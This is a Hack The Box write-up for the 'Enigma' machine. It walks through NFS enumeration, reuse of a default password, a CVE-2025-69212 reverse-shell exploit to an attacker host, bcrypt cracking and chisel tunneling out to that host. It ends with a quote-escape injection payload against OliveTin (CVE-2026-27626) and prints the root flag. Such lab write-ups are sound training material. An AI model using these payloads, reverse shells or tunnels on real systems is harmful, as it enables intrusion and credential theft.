# Enigma — Hack The Box

**OS:** Linux  
**Difficulty:** Easy  
**IP:** 10.129.X.X  

---

## Summary

Enigma is an Easy Linux machine that chains multiple services and lateral movement steps into a 4-stage attack. Initial enumeration reveals NFS shares containing an onboarding document with a default password. This password grants access to Roundcube webmail, where an email leaks OpenSTAManager admin credentials. Exploiting CVE-2025-69212 (OS command injection in P7M file processing) gives a webshell as `www-data`. Lateral movement to `haris` requires cracking a bcrypt hash from the MySQL database. The final escalation to root targets OliveTin, a web-based shell command runner listening on localhost:1337, which is vulnerable to CVE-2026-27626 (command injection through password-type arguments). Chisel port forwarding is used to reach the internal service.

---

## Attack Chain

```
Nmap → SSH, HTTP (nginx), Mail (Dovecot), NFS
  → NFS mount → onboarding doc → default password "Enigma2024!"
    → Roundcube webmail (kevin, sarah) → sarah's email leaks OpenSTAManager creds
      → CVE-2025-69212: OS Command Injection → webshell as www-data
        → MySQL creds from config.inc.php → crack haris bcrypt hash
          → su haris → user.txt
            → Discover OliveTin on 127.0.0.1:1337 (runs as root)
              → Chisel port forward → CVE-2026-27626: Command Injection → root.txt
```

---

## Enumeration

### Port Scan

```bash
nmap -sV -Pn 10.129.X.X
```

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH (publickey only) |
| 80 | HTTP | nginx |
| 110 | POP3 | Dovecot |
| 143 | IMAP | Dovecot |
| 993 | IMAPS | Dovecot |
| 995 | POP3S | Dovecot |
| 111 | RPC | rpcbind |
| 2049 | NFS | NFS v3/v4 |

A wide attack surface: web, mail, and NFS.

### DNS Setup

```bash
echo "10.129.X.X enigma.htb mail001.enigma.htb support_001.enigma.htb" | sudo tee -a /etc/hosts
```

### NFS Enumeration

NFS (Network File System) shares can often be mounted without authentication:

```bash
showmount -e 10.129.X.X
# /srv/nfs/onboarding *
```

The `*` means the share is exported to everyone — no host restriction.

```bash
mkdir /tmp/nfs_mount
sudo mount -t nfs 10.129.X.X:/srv/nfs/onboarding /tmp/nfs_mount
ls /tmp/nfs_mount
```

The onboarding document reveals a **default password: `Enigma2024!`**

---

## Initial Access — Webmail to OpenSTAManager

### Step 1: Roundcube Webmail

Navigate to `http://mail001.enigma.htb` — a Roundcube webmail login page.

Try the default password with common usernames:

```
kevin:Enigma2024!    ← works
sarah:Enigma2024!    ← works
```

**Password reuse is the vulnerability here** — the onboarding default password was never changed by either user.

### Step 2: Credential Discovery in Email

Reading Sarah's inbox reveals an email containing OpenSTAManager admin credentials:

```
URL:      http://support_001.enigma.htb
Username: admin
Password: Ne3s4rtars78s
```

### Step 3: CVE-2025-69212 — OpenSTAManager Command Injection

OpenSTAManager version 2.9.8 is vulnerable to CVE-2025-69212, an OS command injection in the P7M (digitally signed email) file processing functionality.

```bash
python3 exploit.py \
  -t http://support_001.enigma.htb \
  -u admin \
  -p Ne3s4rtars78s \
  --reverse-shell KALI_IP 5555
```

**On Kali:**

```bash
nc -lvnp 5555
```

Shell received as `www-data`.

---

## Lateral Movement — www-data to haris

### Database Credential Extraction

Read the OpenSTAManager configuration file:

```bash
cat /var/www/html/openstamanager/config.inc.php
```

```php
$db_host     = 'localhost';
$db_username = 'brollin';
$db_password = 'Fri3nds@9099';
$db_name     = 'openstamanager';
```

### MySQL Hash Extraction

```bash
mysql -u brollin -p'Fri3nds@9099' openstamanager \
  -e "SELECT username, password FROM zz_users;"
```

| Username | Password Hash |
|----------|---------------|
| admin | (bcrypt hash) |
| haris | `$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC` |

### Cracking the bcrypt Hash

```bash
echo '$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC' > hash.txt
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

**Cracked password:** `bestfriends`

### su to haris

SSH is configured for publickey authentication only, so direct SSH login is not possible. Instead, upgrade the current shell and use `su`:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm

su - haris
# Password: bestfriends
```

**Why TTY upgrade is needed:** The `su` command requires a proper TTY (terminal) to prompt for the password. A raw reverse shell doesn't have one, so we use Python's `pty.spawn()` to allocate a pseudo-terminal first.

---

## User Flag

```bash
cat /home/haris/user.txt
```

---

## Privilege Escalation — OliveTin Command Injection

### Discovery: Internal Services

Always enumerate internal services after lateral movement:

```bash
ss -tlnp
```

This reveals **OliveTin** listening on `127.0.0.1:1337`. Confirm it runs as root:

```bash
ps aux | grep olive
# root ... /usr/local/bin/OliveTin
```

**OliveTin** is a web-based interface that exposes predefined shell commands as clickable buttons. It's designed for simple sysadmin tasks, but runs with the privileges of its service account — in this case, root.

### Port Forwarding with Chisel

Since OliveTin listens only on localhost, we need port forwarding to access it from our Kali machine.

**On Kali (chisel server):**

```bash
chisel server -p 8888 --reverse
```

**On Enigma (chisel client, as haris):**

```bash
cd /tmp
wget http://KALI_IP:8080/chisel
chmod +x chisel
./chisel client KALI_IP:8888 R:1337:127.0.0.1:1337
```

Now access OliveTin at `http://127.0.0.1:1337` from Kali's browser.

### CVE-2026-27626 — OliveTin Command Injection

The OliveTin web interface has a "Backup Database" action with a `db_pass` field of type `password`. OliveTin does not sanitize inputs of type `password` before interpolating them into shell commands.

**The vulnerable command template:**

```bash
mysqldump -u backup_svc -p'{{ db_pass }}' production > /opt/backups/backup.sql
```

**Injection payload in the `db_pass` field:**

```
'; cp /root/root.txt /tmp/flag.txt && chmod 777 /tmp/flag.txt; echo '
```

**What happens after injection:**

```bash
mysqldump -u backup_svc -p''; cp /root/root.txt /tmp/flag.txt && chmod 777 /tmp/flag.txt; echo '' production > /opt/backups/backup.sql
```

The single quote closes the password argument, then our injected commands (`cp` and `chmod`) execute as root, then `echo ''` absorbs the remaining syntax to prevent errors.

### Root Flag

```bash
cat /tmp/flag.txt
# 4b766439047523fa5270dca3c64e31da
```

---

## Flags

| Flag | Value | Location |
|------|-------|----------|
| user.txt | (in `/home/haris/user.txt`) | Via `su haris` |
| root.txt | `4b766439047523fa5270dca3c64e31da` | Via OliveTin command injection |

---

## CVEs Used

| CVE | Component | Type | Description |
|-----|-----------|------|-------------|
| CVE-2025-69212 | OpenSTAManager 2.9.8 | OS Command Injection | Arbitrary command execution via P7M file processing |
| CVE-2026-27626 | OliveTin ≤ 3000.10.0 | Command Injection | Unsanitized `password`-type arguments allow shell injection |

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `showmount` | NFS share enumeration |
| `mount -t nfs` | Mount NFS shares |
| `john` + `rockyou.txt` | Crack bcrypt hash |
| `chisel` | Reverse port forwarding for internal services |
| `python3 pty.spawn` | TTY upgrade for `su` |
| `ss -tlnp` | Discover internal listening services |

---

## Key Takeaways

- **NFS Enumeration** — Always run `showmount -e` during enumeration. NFS shares exported to `*` (everyone) are a common information disclosure vector
- **Password Reuse** — The onboarding default password `Enigma2024!` was never changed by employees. Default credentials from onboarding documents are a real-world finding in enterprise environments
- **Email as an Intelligence Source** — Webmail access provided credentials to a completely different internal application. During a pentest, always read all available emails after gaining mailbox access
- **SSH Publickey ≠ No Lateral Movement** — When SSH only allows key-based auth, `su` from an existing shell is the alternative. This requires a proper TTY (use `python3 -c 'import pty; pty.spawn("/bin/bash")'`)
- **Internal Service Enumeration** — `ss -tlnp` revealed OliveTin on localhost. Internal services that only listen on 127.0.0.1 are often less hardened because developers assume they're inaccessible from outside
- **Chisel Port Forwarding** — Essential tool for reaching internal services. `chisel server --reverse` on attacker + `chisel client R:localport:target:targetport` on victim creates a reverse tunnel
- **Quote Injection** — The OliveTin exploit is a classic single-quote escape from a shell command template. Any web interface that interpolates user input into shell commands is a potential injection target, regardless of the input field type
